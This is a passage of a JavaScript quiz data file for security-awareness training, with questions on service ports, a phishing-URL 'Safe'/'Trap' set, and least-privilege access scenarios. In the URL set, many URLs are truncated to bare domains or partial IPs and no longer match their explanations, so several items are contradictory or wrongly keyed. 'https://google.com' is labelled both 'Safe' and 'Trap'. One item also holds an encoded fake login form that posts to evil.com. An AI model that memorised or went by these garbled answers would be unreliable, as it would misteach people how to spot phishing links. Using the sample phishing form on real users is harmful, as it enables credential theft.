      options: ["NetBIOS Session Service (legacy SMB)", "HTTPS Web Server", "SSH File Transfer", "NTP Clock Sync"],
      answer: "NetBIOS Session Service (legacy SMB)",
      why: "TCP 139 carries SMB over NetBIOS, whereas modern SMB runs directly over TCP 445."
    },
    {
      prompt: "Which port does Apple Remote Desktop (ARD) and screen sharing primarily use on macOS?",
      options: ["TCP/UDP 3283 and TCP 5900", "TCP 3389", "TCP 23", "UDP 69"],
      answer: "TCP/UDP 3283 and TCP 5900",
      why: "macOS Screen Sharing uses VNC (TCP 5900) and Apple Remote Desktop uses port 3283."
    },
    {
      prompt: "A Linux administrator configures a Cockpit web management console. Which default TCP port does Cockpit listen on?",
      options: ["TCP 9090", "TCP 21", "UDP 53", "TCP 110"],
      answer: "TCP 9090",
      why: "Red Hat / Linux Cockpit web admin console listens on TCP 9090 over HTTPS."
    },
    {
      prompt: "Which port is used for encrypted FTPS (FTP over implicit TLS)?",
      options: ["TCP 990", "TCP 22", "TCP 23", "UDP 69"],
      answer: "TCP 990",
      why: "Implicit FTPS uses TCP 990, whereas SFTP uses SSH on TCP 22."
    },
    {
      prompt: "An industrial control network uses Modbus TCP to communicate with PLCs. Which well-known port does Modbus TCP use?",
      options: ["TCP 502", "TCP 443", "UDP 53", "TCP 22"],
      answer: "TCP 502",
      why: "Modbus TCP uses TCP 502 and lacks built-in encryption or authentication, requiring strict OT network segmentation."
    },
    {
      prompt: "Which port does DNP3 (Distributed Network Protocol) use in electric grid and water SCADA systems?",
      options: ["TCP/UDP 20000", "TCP 80", "UDP 123", "TCP 25"],
      answer: "TCP/UDP 20000",
      why: "DNP3 operates on port 20000 in utility and industrial SCADA environments."
    },
    {
      prompt: "A database admin connects to Microsoft SQL Server Browser service to discover named instances. Which UDP port does SQL Browser use?",
      options: ["UDP 1434", "TCP 443", "UDP 53", "TCP 22"],
      answer: "UDP 1434",
      why: "SQL Server Browser listens on UDP 1434 (historically targeted by the SQL Slammer worm)."
    },
    {
      prompt: "Which port is standard for Squid HTTP caching proxy servers?",
      options: ["TCP 3128", "TCP 21", "UDP 161", "TCP 636"],
      answer: "TCP 3128",
      why: "Squid proxy defaults to TCP 3128."
    },
    {
      prompt: "A developer exposes a Jupyter Notebook server on TCP Port 8888 without a password or token. What is the immediate risk?",
      options: ["Anyone can open a Python terminal in the browser and execute OS commands", "Only static HTML images are viewable", "DNS recursion is disabled", "SSL certificates expire immediately"],
      answer: "Anyone can open a Python terminal in the browser and execute OS commands",
      why: "Jupyter Notebooks execute arbitrary Python and shell commands on the host machine."
    },
    {
      prompt: "Which TCP port is the default for Neo4j graph databases (often used by BloodHound for AD attack path mapping)?",
      options: ["TCP 7474 (HTTP) and TCP 7687 (Bolt)", "TCP 22 and TCP 23", "UDP 67 and UDP 68", "TCP 110 and TCP 143"],
      answer: "TCP 7474 (HTTP) and TCP 7687 (Bolt)",
      why: "Neo4j exposes its browser UI on TCP 7474 and Bolt protocol on TCP 7687."
    },
    {
      prompt: "A firewall blocks outbound TCP Port 6667 and TCP 1337 from user subnets. Why are these ports often blocked by default?",
      options: ["They are rarely used by legitimate business apps and frequently used by malware/C2 tools", "They carry Windows Update traffic", "They handle DHCP IP leases", "They encrypt corporate email"],
      answer: "They are rarely used by legitimate business apps and frequently used by malware/C2 tools",
      why: "Restricting non-standard outbound ports reduces the chance of default C2 payloads connecting out."
    },
    {
      prompt: "Which port does Samba on Linux use to provide Windows-compatible file and print sharing?",
      options: ["TCP 445", "TCP 22", "UDP 53", "TCP 25"],
      answer: "TCP 445",
      why: "Samba implements the SMB/CIFS protocol on TCP 445."
    },
    {
      prompt: "An external vulnerability scan finds TCP Port 2121 or 8021 open, returning `220 ProFTPD Server`. What is happening?",
      options: ["An administrator moved FTP to an alternate port, which still sends passwords in cleartext", "It is an encrypted SFTP server", "It is a Kubernetes API node", "It is a DNS root server"],
      answer: "An administrator moved FTP to an alternate port, which still sends passwords in cleartext",
      why: "Security through obscurity (changing port numbers) does not encrypt cleartext FTP traffic."
    },
    {
      prompt: "Which UDP port does SNMP Traps use when network devices push urgent alerts to a monitoring server?",
      options: ["UDP 162", "UDP 161", "UDP 53", "UDP 123"],
      answer: "UDP 162",
      why: "SNMP polling uses UDP 161, while asynchronous device Traps are sent to UDP 162."
    },
    {
      prompt: "A web server listens on TCP Port 8443. What does 8443 usually indicate?",
      options: ["An alternate HTTPS (TLS-encrypted) web interface or admin console", "Cleartext Telnet access", "Unencrypted DNS zone transfer", "Active Directory Kerberos"],
      answer: "An alternate HTTPS (TLS-encrypted) web interface or admin console",
      why: "TCP 8443 is the standard alternate port for HTTPS services (like Tomcat SSL or firewall admin panels)."
    },
    {
      prompt: "Which port does NetFlow / IPFIX network telemetry typically use to send flow records to a collector?",
      options: ["UDP 2055", "TCP 443", "TCP 22", "UDP 67"],
      answer: "UDP 2055",
      why: "Cisco NetFlow collectors commonly listen on UDP 2055 (or 9995)."
    },
    {
      prompt: "An internal host sends SMB traffic over TCP Port 445 to an external IP on the internet. Should perimeter firewalls allow outbound TCP 445?",
      options: ["No, outbound TCP 445 should always be blocked to prevent external NTLM hash capture", "Yes, websites need TCP 445 to load images", "Yes, DNS relies on TCP 445", "Yes, email attachments use TCP 445"],
      answer: "No, outbound TCP 445 should always be blocked to prevent external NTLM hash capture",
      why: "Blocking outbound SMB (TCP 445) prevents attackers from coercing Windows clients into leaking NetNTLMv2 hashes over the internet."
    },
    {
      prompt: "Which port does PostgreSQL use by default, and should it be accessible from the public internet?",
      options: ["TCP 5432, and it should be restricted to private app subnets only", "TCP 3306, and it should be open to 0.0.0.0/0", "UDP 53, and it should be public", "TCP 25, and it should be open to everyone"],
      answer: "TCP 5432, and it should be restricted to private app subnets only",
      why: "Databases (TCP 5432) belong in isolated private subnets accessible only by authorized application servers."
    },
    {
      prompt: "Which protocol uses TCP Port 119 for legacy Usenet newsgroups?",
      options: ["NNTP (Network News Transfer Protocol)", "NTP", "SNMP", "LDAP"],
      answer: "NNTP (Network News Transfer Protocol)",
      why: "NNTP runs on TCP 119 (and NNTPS over TLS uses TCP 563)."
    },
    {
      prompt: "A cloud load balancer listens on TCP 80 and immediately returns `HTTP 301 Moved Permanently` to `https://...` on TCP 443. Is this good security practice?",
      options: ["Yes, redirecting HTTP (80) to HTTPS (443) ensures users always get encrypted connections", "No, TCP 80 must never redirect to TCP 443", "No, HTTP 301 deletes browser cookies", "No, HTTPS runs on TCP 21"],
      answer: "Yes, redirecting HTTP (80) to HTTPS (443) ensures users always get encrypted connections",
      why: "Accepting HTTP on port 80 solely to issue a 301 redirect to HTTPS (443) + HSTS is standard web hardening."
    },
    {
      prompt: "Which port does Active Directory Web Services (ADWS) use to allow PowerShell ActiveDirectory module queries?",
      options: ["TCP 9389", "TCP 80", "UDP 69", "TCP 23"],
      answer: "TCP 9389",
      why: "Active Directory Web Services listens on TCP 9389 on Domain Controllers."
    },
    {
      prompt: "An attacker discovers TCP Port 5000 open on a developer server running an unauthenticated Docker Registry v2. What can they do?",
      options: ["Pull proprietary container images or push poisoned images into deployments", "Only view server CPU temperature", "Reset local Wi-Fi passwords", "Block ICMP pings"],
      answer: "Pull proprietary container images or push poisoned images into deployments",
      why: "Private Docker registries often run on TCP 5000 and must require authentication and TLS."
    },
    {
      prompt: "Which port does Remote Desktop Gateway (RD Gateway) use to encapsulate RDP traffic over HTTPS?",
      options: ["TCP 443", "TCP 3389", "TCP 23", "UDP 69"],
      answer: "TCP 443",
      why: "RD Gateway wraps RDP inside HTTPS (TCP 443), avoiding direct internet exposure of TCP 3389."
    },
    {
      prompt: "Which port is the default for Microsoft Exchange / Outlook RPC over HTTP or MAPI over HTTP?",
      options: ["TCP 443", "TCP 21", "UDP 161", "TCP 23"],
      answer: "TCP 443",
      why: "Modern Exchange client access protocols operate over HTTPS on TCP 443."
    },
    {
      prompt: "A network scan detects UDP Port 1900 open on a corporate laptop. Which consumer discovery protocol uses UDP 1900?",
      options: ["SSDP / UPnP (Universal Plug and Play)", "Kerberos", "BGP", "SFTP"],
      answer: "SSDP / UPnP (Universal Plug and Play)",
      why: "UPnP/SSDP uses UDP 1900 and should be disabled on enterprise networks and perimeter routers."
    },
    {
      prompt: "Which port does Cisco Smart Install (a legacy switch provisioning feature often abused to steal configs) use?",
      options: ["TCP 4786", "TCP 443", "UDP 53", "TCP 22"],
      answer: "TCP 4786",
      why: "Cisco Smart Install listens on TCP 4786 and has been widely exploited when left exposed."
    },
    {
      prompt: "Which TCP port is used by default for Wazuh / OSSEC host-based IDS agent communication?",
      options: ["TCP 1514", "TCP 80", "UDP 53", "TCP 25"],
      answer: "TCP 1514",
      why: "Wazuh and OSSEC agents report telemetry to the manager over TCP 1514 (and enroll on TCP 1515)."
    },
    {
      prompt: "You see established connections on TCP Port 443 to a known cloud storage provider, while TCP Port 22 is blocked outbound. Why do attackers favor TCP 443 for C2 traffic?",
      options: ["Outbound TCP 443 is almost always allowed through firewalls and blends in with normal HTTPS web traffic", "TCP 443 bypasses CPU limits", "TCP 443 disables antivirus automatically", "TCP 443 requires no IP routing"],
      answer: "Outbound TCP 443 is almost always allowed through firewalls and blends in with normal HTTPS web traffic",
      why: "Using HTTPS (TCP 443) lets malware blend into normal encrypted web traffic unless TLS inspection is enabled."
    },
    {
      prompt: "Which port does Icinga / Nagios NRPE remote monitoring agent listen on by default?",
      options: ["TCP 5666", "TCP 21", "UDP 67", "TCP 110"],
      answer: "TCP 5666",
      why: "Nagios NRPE defaults to TCP 5666."
    }
  ],
  url: [
     {
      context: "Microsoft 365 SSO login prompt from an email link",
      url: "https://session-verify.co",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'session-verify.co', not 'microsoftonline.com'."
    },
    {
      context: "Checking your GitHub pull requests",
      url: "https://github.com",
      answer: "Safe",
      why: "Official HTTPS URL on github.com."
    },
    {
      context: "Bank of America online banking sign-in",
      url: "https://bankofamerica.com",
      answer: "Safe",
      why: "Legitimate subdomain ('secure') under the official 'bankofamerica.com' domain."
    },
    {
      context: "Google Drive shared document link",
      url: "https://198.51.100",
      answer: "Trap",
      why: "URL credential-prefix trick: everything before the '@' symbol is ignored as a username, sending your browser to IP 198.51.100.77."
    },
    {
      context: "Signing into AWS Management Console",
      url: "https://amazon.com",
      answer: "Safe",
      why: "Official AWS regional console subdomain under 'amazon.com'."
    },
    {
      context: "PayPal invoice dispute link",
      url: "https://paypa1.com",
      answer: "Trap",
      why: "Typosquatting: the lowercase 'l' in PayPal is replaced with the number '1' ('paypa1.com')."
    },
    {
      context: "Opening a Zoom meeting from your calendar",
      url: "https://zoom.us",
      answer: "Safe",
      why: "Valid enterprise subdomain under Zoom's official 'zoom.us' domain."
    },
    {
      context: "Okta single sign-on redirect",
      url: "https://company-okta.com",
      answer: "Trap",
      why: "Lookalike domain ('company-okta.com') instead of the official 'okta.com' subdomain."
    },
    {
      context: "Downloading the latest Python release",
      url: "https://python.org",
      answer: "Safe",
      why: "Official Python Software Foundation domain ('python.org') over HTTPS."
    },
    {
      context: "DocuSign contract signature request",
      url: "https://docusign.net",
      answer: "Safe",
      why: "Official DocuSign regional signing domain ('docusign.net')."
    },
    {
      context: "Apple ID password reset page",
      url: "https://account-recovery.info",
      answer: "Trap",
      why: "The real domain is 'account-recovery.info', using 'apple.com' as a deceptive subdomain."
    },
    {
      context: "Checking a CVE advisory on NIST NVD",
      url: "https://nist.gov",
      answer: "Safe",
      why: "Official US government '.gov' vulnerability database domain ('nist.gov')."
    },
    {
      context: "Internal HR Workday portal bookmark",
      url: "http://10.24.8",
      answer: "Trap",
      why: "Unencrypted HTTP on a raw private IP serving a '.php' page instead of the official HTTPS 'myworkday.com' portal."
    },
    {
      context: "Slack workspace desktop authorization",
      url: "https://slack.com",
      answer: "Safe",
      why: "Official Slack web client domain ('slack.com')."
    },
    {
      context: "Amazon Prime membership renewal notice",
      url: "https://com-billing-update.net",
      answer: "Trap",
      why: "Deceptive hyphenated domain: the actual domain is 'com-billing-update.net', not 'amazon.com'."
    },
    {
      context: "Reading Cloudflare DNS documentation",
      url: "https://cloudflare.com",
      answer: "Safe",
      why: "Official Cloudflare developer documentation subdomain ('cloudflare.com')."
    },
    {
      context: "Google OAuth consent prompt",
      url: "https://google.com",
      answer: "Safe",
      why: "Authentic Google Accounts OAuth endpoint on 'google.com'."
    },
    {
      context: "FedEx package tracking link from SMS",
      url: "https://track-parcel-id.xyz",
      answer: "Trap",
      why: "The real domain is 'track-parcel-id.xyz' using a '.xyz' TLD frequently abused for smishing."
    },
    {
      context: "Microsoft Azure Portal dashboard",
      url: "https://azure.com",
      answer: "Safe",
      why: "Official Microsoft Azure management portal ('azure.com')."
    },
    {
      context: "LinkedIn recruiter message link",
      url: "https://linkedln.com",
      answer: "Trap",
      why: "Typosquatting: the 'i' in LinkedIn is replaced with a lowercase 'L' ('linkedln.com')."
    },
    {
      context: "Downloading Visual Studio Code",
      url: "https://visualstudio.com",
      answer: "Safe",
      why: "Official Microsoft Visual Studio Code download domain ('visualstudio.com')."
    },
    {
      context: "Dropbox shared PDF invoice",
      url: "https://dropbox.com",
      answer: "Safe",
      why: "Standard HTTPS Dropbox file share link on 'dropbox.com'."
    },
    {
      context: "Chase Bank security alert link",
      url: "https://chase-verify-alert.com",
      answer: "Trap",
      why: "Unofficial domain ('chase-verify-alert.com') instead of 'chase.com'."
    },
    {
      context: "Checking MITRE ATT&CK technique details",
      url: "https://mitre.org",
      answer: "Safe",
      why: "Official MITRE ATT&CK knowledge base domain ('attack.mitre.org')."
    },
    {
      context: "Open redirect abuse on a legitimate site",
      url: "https://google.com",
      answer: "Trap",
      why: "Open redirect parameter ('?q=') bouncing you away from Google directly to an external '.ru' phishing site."
    },
    {
      context: "Signing into Atlassian Jira",
      url: "https://atlassian.com",
      answer: "Safe",
      why: "Official Atlassian identity login domain ('atlassian.com')."
    },
    {
      context: "Punycode / IDN homograph attack link",
      url: "https://xn--microsft-90a.com",
      answer: "Trap",
      why: "Punycode ('xn--') domain impersonating Microsoft using lookalike Unicode characters."
    },
    {
      context: "Checking Stripe payment dashboard",
      url: "https://stripe.com",
      answer: "Safe",
      why: "Official Stripe dashboard domain ('stripe.com')."
    },
    {
      context: "IRS tax transcript download link",
      url: "https://irs.gov",
      answer: "Safe",
      why: "Official US Internal Revenue Service domain ('irs.gov')."
    },
    {
      context: "Urgent Netflix billing update link",
      url: "https://user-billing-renew.com",
      answer: "Trap",
      why: "The registered domain is 'user-billing-renew.com', not 'netflix.com'."
    },
    {
      context: "Viewing a Trello project board",
      url: "https://trello.com",
      answer: "Safe",
      why: "Official Trello domain ('trello.com')."
    },
    {
      context: "Downloading a Windows security patch",
      url: "http://download-cdn.net",
      answer: "Trap",
      why: "Unencrypted HTTP link on an unofficial domain ('download-cdn.net') serving a raw '.exe' file."
    },
    {
      context: "Checking Have I Been Pwned for breach exposure",
      url: "https://haveibeenpwned.com",
      answer: "Safe",
      why: "Official HTTPS domain for the Have I Been Pwned breach notification service."
    },
    {
      context: "Adobe Creative Cloud sign-in",
      url: "https://adobe.com",
      answer: "Safe",
      why: "Official Adobe authentication subdomain under 'adobe.com'."
    },
    {
      context: "Salesforce CRM login from email",
      url: "https://saiesforce.com",
      answer: "Trap",
      why: "Homoglyph trick: a capital 'I' replaces the lowercase 'l' in 'saIesforce.com'."
    },
    {
      context: "Reading OWASP Top 10 security documentation",
      url: "https://owasp.org",
      answer: "Safe",
      why: "Official OWASP Foundation domain ('owasp.org')."
    },
    {
      context: "USPS redelivery fee prompt",
      url: "https://usps-redelivery-schedule.top",
      answer: "Trap",
      why: "Fake domain on a '.top' TLD instead of the official 'usps.com' domain."
    },
    {
      context: "Signing into CrowdStrike Falcon US-1 console",
      url: "https://crowdstrike.com",
      answer: "Safe",
      why: "Official CrowdStrike Falcon console URL ('crowdstrike.com')."
    },
    {
      context: "Data URI phishing page in browser address bar",
      url: "data:text/html;base64,PGh0bWw+PGZvcm0gYWN0aW9uPSJodHRwOi8vZXZpbC5jb20iPg==",
      answer: "Trap",
      why: "A 'data:text/html' URI renders a local fake login page right inside the browser without hosting a domain."
    },
    {
      context: "Checking CISA Known Exploited Vulnerabilities catalog",
      url: "https://cisa.gov",
      answer: "Safe",
      why: "Official US Cybersecurity and Infrastructure Security Agency domain ('cisa.gov')."
    },
    {
      context: "ServiceNow IT support ticket link",
      url: "https://service-now.com",
      answer: "Safe",
      why: "Official ServiceNow enterprise instance domain ('service-now.com')."
    },
    {
      context: "Wells Fargo account verification link",
      url: "https://online-secure-auth.com",
      answer: "Trap",
      why: "The actual domain is 'online-secure-auth.com', not 'wellsfargo.com'."
    },
    {
      context: "Checking Docker Hub official Nginx image",
      url: "https://docker.com",
      answer: "Safe",
      why: "Official Docker Hub domain ('docker.com')."
    },
    {
      context: "Microsoft Teams voice message notification link",
      url: "https://audio-player.live",
      answer: "Trap",
      why: "Subdomain spoofing: the real domain is 'audio-player.live', not 'microsoft.com'."
    },
    {
      context: "Accessing Google Cloud Console",
      url: "https://google.com",
      answer: "Safe",
      why: "Official Google Cloud Platform console domain ('google.com')."
    },
    {
      context: "Bitwarden web vault sign-in",
      url: "https://bitwarden.com",
      answer: "Safe",
      why: "Official Bitwarden web vault domain ('bitwarden.com')."
    },
    {
      context: "DHL customs clearance payment link",
      url: "https://express-duty-pay.org",
      answer: "Trap",
      why: "The actual domain is 'express-duty-pay.org', using 'dhl.com' as a prefix subdomain."
    },
    {
      context: "Checking Let's Encrypt documentation",
      url: "https://letsencrypt.org",
      answer: "Safe",
      why: "Official Let's Encrypt certificate authority domain ('letsencrypt.org')."
    },
    {
      context: "GitHub OAuth app authorization prompt",
      url: "https://github.com",
      answer: "Safe",
      why: "Official GitHub OAuth authorization endpoint on 'github.com'."
    },
    {
      context: "Zoom software update prompt from a browser popup",
      url: "https://zoom-us-download.com",
      answer: "Trap",
      why: "Trojanized installer hosted on 'zoom-us-download.com' instead of the official 'zoom.us' domain."
    }
        ,{
      context: "Signing into Datadog observability dashboard",
      url: "https://datadoghq.com",
      answer: "Safe",
      why: "Official Datadog web application domain ('datadoghq.com')."
    },
    {
      context: "Microsoft 365 quarantine release link",
      url: "https://quarantine-msg.net",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'quarantine-msg.net', not 'office.com'."
    },
    {
      context: "Checking CVE details on CVE.org",
      url: "https://cve.org",
      answer: "Safe",
      why: "Official CVE program domain ('cve.org')."
    },
    {
      context: "Intuit QuickBooks invoice payment portal",
      url: "https://quickbooks-intuit-billing.com",
      answer: "Trap",
      why: "Unofficial lookalike domain ('quickbooks-intuit-billing.com') instead of 'intuit.com'."
    },
    {
      context: "Accessing Cisco Meraki cloud dashboard",
      url: "https://meraki.com",
      answer: "Safe",
      why: "Official Cisco Meraki cloud management domain ('meraki.com')."
    },
    {
      context: "WhatsApp Web QR code pairing page",
      url: "https://web-whatsapp-connect.org",
      answer: "Trap",
      why: "Scam domain ('web-whatsapp-connect.org') designed to hijack WhatsApp Web sessions; the real URL is 'whatsapp.com'."
    },
    {
      context: "Downloading Ubuntu Server ISO image",
      url: "https://ubuntu.com",
      answer: "Safe",
      why: "Official Canonical Ubuntu download domain ('ubuntu.com')."
    },
    {
      context: "Capital One credit card fraud alert link",
      url: "https://card-check.info",
      answer: "Trap",
      why: "The registered domain is 'card-check.info', using 'capitalone.com' as a deceptive subdomain."
    },
    {
      context: "Checking Notion team wiki workspace",
      url: "https://notion.so",
      answer: "Safe",
      why: "Official Notion domain ('notion.so')."
    },
    {
      context: "Spotify Family plan payment update",
      url: "https://spotlfy.com",
      answer: "Trap",
      why: "Typosquatting: the 'i' in Spotify is replaced with a lowercase 'L' ('spotlfy.com')."
    },
    {
      context: "Signing into SentinelOne management console",
      url: "https://sentinelone.net",
      answer: "Safe",
      why: "Official SentinelOne cloud tenant domain ('sentinelone.net')."
    },
    {
      context: "Shortened URL in an urgent HR payroll email",
      url: "https://bit.ly",
      answer: "Trap",
      why: "Public URL shorteners in urgent payroll emails mask the true destination and bypass basic link inspection."
    },
    {
      context: "Reading Wireshark protocol documentation",
      url: "https://wireshark.org",
      answer: "Safe",
      why: "Official Wireshark Foundation domain ('wireshark.org')."
    },
    {
      context: "Adobe Acrobat PDF viewer update prompt",
      url: "http://adobe-reader-update.co",
      answer: "Trap",
      why: "Unencrypted HTTP download of an '.msi' installer from an unofficial '.co' domain."
    },
    {
      context: "Checking Vercel deployment dashboard",
      url: "https://vercel.com",
      answer: "Safe",
      why: "Official Vercel platform domain ('vercel.com')."
    },
    {
      context: "Instagram copyright infringement appeal link",
      url: "https://badge-review.net",
      answer: "Trap",
      why: "Classic social media account takeover lure hosted on 'badge-review.net'."
    },
    {
      context: "Accessing Splunk Cloud search head",
      url: "https://splunkcloud.com",
      answer: "Safe",
      why: "Official Splunk Cloud tenant subdomain under 'splunkcloud.com'."
    },
    {
      context: "Browser address bar showing local file execution",
      url: "file:///C:/Users/Public/Downloads/Invoice_2026.html",
      answer: "Trap",
      why: "Opening a downloaded local '.html' file via 'file:///' is a hallmark of HTML smuggling phishing pages."
    },
    {
      context: "Checking Mozilla MDN Web Security headers guide",
      url: "https://mozilla.org",
      answer: "Safe",
      why: "Official Mozilla Developer Network domain ('mozilla.org')."
    },
    {
      context: "Citibank wire transfer confirmation link",
      url: "https://citi.com",
      answer: "Safe",
      why: "Official Citibank online banking domain ('citi.com')."
    },
    {
      context: "Telegram Desktop verification message link",
      url: "https://telegram-security-bot.com",
      answer: "Trap",
      why: "Unofficial domain ('telegram-security-bot.com') attempting to steal Telegram login codes; the real domain is 'telegram.org'."
    },
    {
      context: "Signing into PagerDuty on-call schedule",
      url: "https://pagerduty.com",
      answer: "Safe",
      why: "Official PagerDuty workspace subdomain ('pagerduty.com')."
    },
    {
      context: "Google Workspace storage quota upgrade link",
      url: "https://storage-expand.org",
      answer: "Trap",
      why: "Subdomain spoofing: the actual domain is 'storage-expand.org', not 'google.com'."
    },
    {
      context: "Checking Kali Linux official tools documentation",
      url: "https://kali.org",
      answer: "Safe",
      why: "Official Kali Linux domain ('kali.org')."
    },
    {
      context: "Discord Nitro free gift link from a DM",
      url: "https://dlscord.com",
      answer: "Trap",
      why: "Typosquatting: 'dlscord.com' uses a lowercase 'L' instead of 'i' to steal Discord tokens."
    },
    {
      context: "Accessing MongoDB Atlas cloud database console",
      url: "https://mongodb.com",
      answer: "Safe",
      why: "Official MongoDB Atlas cloud domain ('mongodb.com')."
    },
    {
      context: "American Express card suspension alert link",
      url: "https://americanexpress.com",
      answer: "Safe",
      why: "Official American Express login domain ('americanexpress.com')."
    },
    {
      context: "OneDrive shared spreadsheet link with raw IP port",
      url: "http://45.133.1",
      answer: "Trap",
      why: "Unencrypted HTTP connection to a raw IP address on port 8080 impersonating OneDrive."
    },
    {
      context: "Checking Postman API platform workspace",
      url: "https://postman.co",
      answer: "Safe",
      why: "Official Postman web workspace domain ('postman.co')."
    },
    {
      context: "Coinbase account withdrawal freeze link",
      url: "https://coinbase-support-desk.com",
      answer: "Trap",
      why: "Unofficial domain ('coinbase-support-desk.com') instead of 'coinbase.com'."
    },
    {
      context: "Signing into Duo Security Admin Panel",
      url: "https://duosecurity.com",
      answer: "Safe",
      why: "Official Cisco Duo administrative console subdomain ('duosecurity.com')."
    },
    {
      context: "Blob URI credential harvesting page",
      url: "blob:https://evil-site.net",
      answer: "Trap",
      why: "A 'blob:' URI generated in browser memory by a malicious script to evade static URL blocklists."
    },
    {
      context: "Checking GitLab repository merge requests",
      url: "https://gitlab.com",
      answer: "Safe",
      why: "Official GitLab SaaS domain ('gitlab.com')."
    },
    {
      context: "WeTransfer file download link from unknown sender",
      url: "https://file-gateway.net",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'file-gateway.net', not 'wetransfer.com'."
    },
    {
      context: "Accessing Twilio console messaging logs",
      url: "https://twilio.com",
      answer: "Safe",
      why: "Official Twilio console domain ('twilio.com')."
    },
    {
      context: "Steam gaming account trade offer link",
      url: "https://steamcommunity.com",
      answer: "Safe",
      why: "Official Valve Steam Community domain ('steamcommunity.com')."
    },
    {
      context: "Fake Steam community trade link",
      url: "https://steamcommunlty.com",
      answer: "Trap",
      why: "Typosquatting: 'steamcommunlty.com' swaps 'i' for 'l' to hijack Steam accounts."
    },
    {
      context: "Checking Sentry application error tracking",
      url: "https://sentry.io",
      answer: "Safe",
      why: "Official Sentry SaaS tenant subdomain ('sentry.io')."
    },
    {
      context: "Microsoft Authenticator MFA reset link",
      url: "https://microsoft.com",
      answer: "Safe",
      why: "Official Microsoft My Sign-Ins security management portal ('microsoft.com')."
    },
    {
      context: "Fake Microsoft MFA security info portal",
      url: "https://mysignins-microsoft.com",
      answer: "Trap",
      why: "Hyphenated lookalike domain ('mysignins-microsoft.com') instead of a true '.microsoft.com' subdomain."
    },
    {
      context: "Checking Linear engineering issue tracker",
      url: "https://linear.app",
      answer: "Safe",
      why: "Official Linear domain ('linear.app')."
    },
    {
      context: "UPS delivery address update SMS link",
      url: "https://com-track-delivery.info",
      answer: "Trap",
      why: "The real domain is 'com-track-delivery.info', not 'ups.com'."
    },
    {
      context: "Accessing Cloudflare Zero Trust dashboard",
      url: "https://cloudflare.com",
      answer: "Safe",
      why: "Official Cloudflare Zero Trust portal under 'cloudflare.com'."
    },
    {
      context: "Open redirect chained through LinkedIn",
      url: "https://linkedin.com",
      answer: "Trap",
      why: "Abuses LinkedIn's redirect parameter to forward victims to an external '.xyz' credential harvester."
    },
    {
      context: "Checking HubSpot CRM contacts",
      url: "https://hubspot.com",
      answer: "Safe",
      why: "Official HubSpot application domain ('hubspot.com')."
    },
    {
      context: "Fake Zoom enterprise SSO login",
      url: "https://meeting-auth.com",
      answer: "Trap",
      why: "Subdomain spoofing: the registered domain is 'meeting-auth.com', not 'zoom.us'."
    },
    {
      context: "Downloading 7-Zip file archiver",
      url: "https://7-zip.org",
      answer: "Safe",
      why: "Official 7-Zip project domain ('7-zip.org')."
    },
    {
      context: "Fake 7-Zip download from search ad",
      url: "https://7zip-windows-download.net",
      answer: "Trap",
      why: "Malvertising lookalike domain ('7zip-windows-download.net') serving trojanized installers."
    },
    {
      context: "Checking Asana team project timeline",
      url: "https://asana.com",
      answer: "Safe",
      why: "Official Asana web application domain ('asana.com')."
    },
    {
      context: "URL using hexadecimal IP encoding to hide destination",
      url: "http://127.0.0",
      answer: "Trap",
      why: "Hexadecimal IP obfuscation ('0x7f000001' = 127.0.0.1) is used to bypass naive URL filters and confuse users."
    }
  ],
  auth: [
      {
      prompt: "A summer marketing intern submits a ticket requesting Domain Admin privileges so they can install Adobe Illustrator on their laptop.",
      options: [
        "Deny and have IT deploy Adobe Illustrator via self-service MDM",
        "Grant temporary Domain Admin for 30 days",
        "Share the IT helpdesk admin password in Slack",
        "Add the intern to the Enterprise Admins group"
      ],
      answer: "Deny and have IT deploy Adobe Illustrator via self-service MDM",
      why: "Least privilege forbids granting Domain Admin rights for routine software installations; use managed app deployment instead."
    },
    {
      prompt: "An engineer transfers from the Cloud Infrastructure team to Product Marketing. What should happen to their AWS production IAM permissions?",
      options: [
        "Revoke all AWS infrastructure permissions immediately upon role transfer",
        "Leave them active in case Cloud Infra needs help later",
        "Convert their IAM role to read-only across all prod databases",
        "Wait until next year's annual audit to review them"
      ],
      answer: "Revoke all AWS infrastructure permissions immediately upon role transfer",
      why: "Privilege creep occurs when old permissions linger after internal job transfers; access must match current job duties."
    },
    {
      prompt: "A developer asks to both write production payment code AND approve their own pull requests for deployment without peer review.",
      options: [
        "Deny and enforce Separation of Duties requiring independent peer approval",
        "Approve if the developer promises to test locally",
        "Disable branch protection rules on weekends",
        "Allow self-approval for changes under 50 lines"
      ],
      answer: "Deny and enforce Separation of Duties requiring independent peer approval",
      why: "Separation of Duties prevents a single individual from unilaterally introducing malicious or unreviewed code into production."
    },
    {
      prompt: "A third-party HVAC contractor needs remote access to view building thermostat telemetry on an isolated IoT VLAN for 2 weeks.",
      options: [
        "Provision a time-bound, MFA-protected account scoped strictly to the IoT VLAN",
        "Give them a permanent corporate Active Directory domain account",
        "Open RDP port 3389 directly to the internet",
        "Share a generic vendor password used by all contractors"
      ],
      answer: "Provision a time-bound, MFA-protected account scoped strictly to the IoT VLAN",
      why: "Vendor access must be uniquely attributable, time-bound, MFA-enforced, and segmented to the exact system needed."
    },
    {
      prompt: "Four SOC analysts share a single 'soc_admin@company.com' login for the EDR console because individual licenses cost extra.",
      options: [
        "Enforce individual named user accounts for accountability and audit trails",
        "Approve as long as they change the shared password quarterly",
        "Store the shared password in a pinned Slack message",
        "Disable MFA on the shared account so everyone can log in easily"
      ],
      answer: "Enforce individual named user accounts for accountability and audit trails",
      why: "Shared accounts destroy non-repudiation, making it impossible to trace who performed an action during an audit or breach."
    },
    {
      prompt: "An employee is terminated involuntarily at 10:00 AM. When should their SSO, VPN, email, and badge access be revoked?",
      options: [
        "Immediately prior to or at the exact moment of termination",
        "At 5:00 PM at the end of the business day",
        "After the employee returns their laptop by mail next week",
        "During the monthly HR roster cleanup"
      ],
      answer: "Immediately prior to or at the exact moment of termination",
      why: "Immediate deprovisioning prevents disgruntled insiders from deleting data, exfiltrating files, or sabotaging systems."
    },
    {
      prompt: "A junior analyst asks for permanent write access to the production SIEM index retention settings so they can tweak dashboards.",
      options: [
        "Grant read/dashboard-builder access only, keeping admin retention settings restricted",
        "Grant full SIEM administrator privileges",
        "Disable audit logging of SIEM configuration changes",
        "Give them root SSH access to the SIEM indexer"
      ],
      answer: "Grant read/dashboard-builder access only, keeping admin retention settings restricted",
      why: "Granting only the permissions needed to build dashboards protects log integrity from accidental or malicious tampering."
    },
    {
